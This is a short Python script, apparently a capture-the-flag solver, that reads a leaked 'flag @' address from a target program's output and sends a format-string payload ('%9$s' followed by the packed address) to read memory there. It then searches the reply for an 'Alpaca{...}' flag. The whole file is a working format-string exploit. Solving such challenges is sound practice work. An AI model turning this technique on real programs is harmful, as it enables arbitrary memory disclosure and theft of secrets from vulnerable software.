import os,re,struct,sys,time,select
b=b''
while b'flag @' not in b or not b.endswith(b'\n'):
    c=os.read(0,256)
    if not c: break
    b+=c
a=int(re.search(rb"flag @ (0x[0-9a-fA-F]+)",b).group(1),16)
os.write(1,b"%9$sAAAA"+struct.pack("<Q",a)[:6]+b"\x00")
r=b''; end=time.time()+4
while time.time()<end:
    x,_,_=select.select([0],[],[],0.3)
    if x:
        c=os.read(0,4096)
        if not c: break
        r+=c
sys.stderr.write(repr(b+r)+"\n")
m=re.search(rb'Alpaca\{[^}]*\}',r)
if m: sys.stderr.write("RESULT:"+m.group(0).decode()+"\n")
